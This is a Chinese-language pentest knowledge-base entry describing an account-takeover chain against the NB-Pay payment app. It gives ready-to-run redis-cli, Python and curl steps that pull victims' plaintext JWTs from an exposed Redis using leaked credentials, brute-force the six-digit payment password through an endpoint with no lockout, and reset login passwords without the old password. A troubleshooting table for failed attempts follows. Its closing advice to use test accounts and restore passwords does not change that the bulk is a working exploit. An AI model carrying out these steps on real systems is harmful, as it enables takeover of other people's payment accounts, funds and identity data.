# NB-Pay 支付 APP：forget-password 免旧密码改登录密码 + Redis 明文 JWT 缓存 = 账户接管

> 一句话：**6 位交易密码就是「改登录密码」的唯一凭据，而受害者的 API JWT 明文躺在公网 Redis 里。**
> 与 KB #39557 的分工：#39557 走的是「MySQL root 凭据 → 明文 google_secret → 管理员后台 2FA 绕过」；
> 本条完全不碰管理员表，走的是「普通用户 JWT → 交易密码 oracle → 重置登录密码」，是另一条独立路径，
> 影响面是**任意已登录 App 用户**（含商户），不是后台管理员。

---

## 0. 前置条件

| 项 | 要求 |
|---|---|
| 服务入口 | `http://<IP>:8890`，context path `/new-pay-app`（8890 = 支付 APP 服务端；同一台机器还会另起 8891 支付总后台 / 8892 商户后台，别混） |
| Redis | `<REDIS_HOST>:6379`，口令来自同一份泄露的 `application-*.yml` 的 `redis.password` |
| 会话 | 受害者一条**有效**的 API JWT（从 Redis 缓存取，不需要知道受害者口令） |
| 交易密码 | 目标账号已设 6 位交易密码（NB-Pay 默认/弱口令常见 `123456`） |
| 网络 | 执行机有系统代理时必须 `curl --noproxy '*'` / `requests trust_env=False`，否则代理挑战页会造出假 200 假 JSON |
| 路由核对 | 先用 8890 的 `/new-pay-app/v3/api-docs` 拿准确路径名，不要凭猜 |

源码里的 root cause（`apy-app` `LoginServiceImpl`）：
- `forgetPassword` 只校验 `verificationCode` + `userInfo.getPaymentPassword().equals(hashPassword(...))`，然后**直接 `updateLoginPassword`** —— 无旧密码、无短信/邮箱。
- `checkParam` 只比对 JWT 里的 `userId` 与 body 里的 `userId`，**没有 Redis 会话强校验**；该方法也没有 `@CheckTokenAnnotation`。
- 结果：持有一条与目标 `userId` 对应的 JWT（哪怕早已被缓存/泄露），就能改它的登录密码。

---

## 1. 从 Redis 取受害者 API JWT（只读）

```bash
# 只读，禁止 KEYS *；用 SCAN 增量
redis-cli -h <REDIS_HOST> -p 6379 -a '<REDIS_PWD>' --no-auth-warning \
  SCAN 0 MATCH 'app:token:*' COUNT 100
# 本实例实测 110 个 key，形态：app:token:<userId>

redis-cli -h <REDIS_HOST> -p 6379 -a '<REDIS_PWD>' --no-auth-warning \
  GET app:token:<userId>
# 返回值即该用户的明文 API JWT（eyJ0eXAiOiJKV1Qi...）
```

判据：`GET app:token:<某个从未在验证机登录过的 userId>` 也能取到 JWT ⇒ 该 JWT 是服务端缓存，不是我方会话残留，可直接用于下一步。

Python 等价（`redis` 包）：

```python
import redis
r = redis.Redis(host='<REDIS_HOST>', port=6379, password='<REDIS_PWD>',
                socket_connect_timeout=5, decode_responses=True)
print(r.ping())                                  # True
keys = [k for k in r.scan_iter(match='app:token:*', count=200)]
tok = r.get('app:token:<userId>')                # 明文 JWT
```

---

## 2. 交易密码校验 = 无限次 oracle（无锁定、无频控）

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -H 'Authorization: <JWT>' \
  -d '{"loginAccount":"<account>","paymentPassword":"<6位>","userId":"<userId>","verifyType":2}' \
  http://<IP>:8890/new-pay-app/api/.../verify-payment-password
```

响应语义（实测）：

| 输入 | 响应 |
|---|---|
| 正确交易密码 | `{"code":200,"msg":"success"}` |
| 错误（如 `000000`） | `{"code":4009,"msg":"支付密码错误！"}` |
| 连续 8 次错误 | 仍 `4009`，无 429、无锁定、无验证码 |

⇒ 6 位数字空间 1e6，在无锁定的前提下属可枚举；即使不枚举，弱口令字典几发即中。

---

## 3. 用 JWT + 交易密码重设登录密码

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -H 'Authorization: <JWT>' \
  -d '{"loginPassword":"<新口令>","paymentPassword":"<6位>","userId":"<userId>","verificationCode":"<自生成图形码>"}' \
  http://<IP>:8890/new-pay-app/api/.../forget-password
# => {"code":200,"msg":"success"}
```

要点：
- `userId` 必须与 JWT 里的 `userId` 一致（`checkParam` 只比这一项，是唯一关卡）。
- `verificationCode` 为前端自生成/本地算法生成的图形码（OpenAPI 与前端 chunk 里可还原），不是短信码。
- **不需要**旧登录密码、**不需要**短信/邮箱验证码、**不需要**管理员身份。

---

## 4. 登录验证（判据闭环）

```bash
# 新口令 → 200 + authorization（接管成功）
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"loginAccount":"<account>","passWord":"<新口令>"}' \
  http://<IP>:8890/new-pay-app/api/.../login
# => {"code":200,"msg":"成功！","data":{"authorization":"eyJ..."}}

# 旧口令 → 4008（证明口令确实被改掉了，不是误报）
# => {"code":4008,"msg":"登录密码错误！"}
```

拿到 `authorization` 后即为该用户的完整 App 会话（可读其钱包地址、订单、实名信息等），
若目标同时是商户号，商户后台侧接口同样可打。

---

## 5. 失败原因速查

| 现象 | 根因 | 对策 |
|---|---|---|
| `4009 支付密码错误！` | 交易密码不对；或 `verificationCode` 生成算法不对（先过图形码再判密码） | 先单独跑第 2 步确认交易密码；图形码按前端 chunk 还原 |
| `4008 登录密码错误！` | 旧口令还在用，说明第 3 步没成功 | 回查 forget-password 响应与 body 字段名（`loginPassword` 而非 `passWord`） |
| `401/403` | JWT 与 body `userId` 不是同一个人（`checkParam` 不过） | 用 `app:token:<同一个 userId>` 取 token |
| 全部返回代理页/HTML | 走了系统代理 | `curl --noproxy '*'`，`requests trust_env=False` |
| Redis `NOAUTH` / `WRONGPASS` | 配置里 `redis.password` 取自别的环境（dev/test/prod） | 逐份 `application-*.yml` 拿口令各试一次 |
| `SCAN` 结果里 key 名不是 `app:token:` | 不同版本前缀不同 | `SCAN 0 MATCH '*:token:*'` 再收敛 |

---

## 6. 最小副作用与合规收尾

1. 只用**自建/测试账号**做闭环验证；验证前记录原登录口令。
2. 测完立即用同一 `forget-password` 端点把口令**复原**，再登录一次确认 200。
3. 不做批量改密、不碰真实用户；Redis 只 `GET` 单个 key，不 `KEYS *`、不写键。
4. 报告口径：写「任意外部可读取的缓存 JWT + 无锁定交易密码 oracle ⇒ 可重置任意已登录用户登录口令」，
   字段名/响应码可写，token 与口令一律 `<REDACTED>`。

---

## 7. 判据速查（一句话）

`SCAN app:token:<userId>` 能取到明文 JWT **且** `verify-payment-password` 对错误密码返回 4009 而无锁定 **且**
`forget-password` 仅凭该 JWT + 正确交易密码就回 `200` 且旧口令随即 4008
⇒ 账户接管成立（critical：非预期获取他人账户控制权，可操作其资金/资料）。